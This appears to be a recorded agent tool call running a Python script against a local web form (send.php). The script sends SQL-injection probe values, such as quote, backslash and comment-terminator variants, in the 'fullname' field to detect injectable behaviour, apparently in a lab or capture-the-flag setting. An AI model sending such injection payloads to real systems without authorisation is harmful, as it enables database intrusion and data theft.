# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse\n\ndef post(fields, path='/send.php'):\n    body=urllib.parse.urlencode(fields)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=15)\n    c.request('POST',path,body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()\n    return r.status, ('Contact sent successfully' in b), ('Welcome!' in b), len(b)\n\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\n# 极端长度探测截断\nprint('base', post(base))\nlong_a='A'*100+\"'\"\nprint('long-quote', post({**base,'fullname':long_a}))\n# bool 通道再验证（之前 python urllib 得 False，现 http.client True）——确认差异来自 Accept-Encoding 等\n# 单引号注入更多变体: 反斜杠\nfor p in [\"test\\\\\", \"test'\\\\\", \"test`,\", \"test',('\", \"test')\", \"test')-- \", \"test\\\"-- \"]:\n    print(repr(p), post({**base,'fullname':p}))\nPY"},"identifier":"quote_variants_v2"}
```

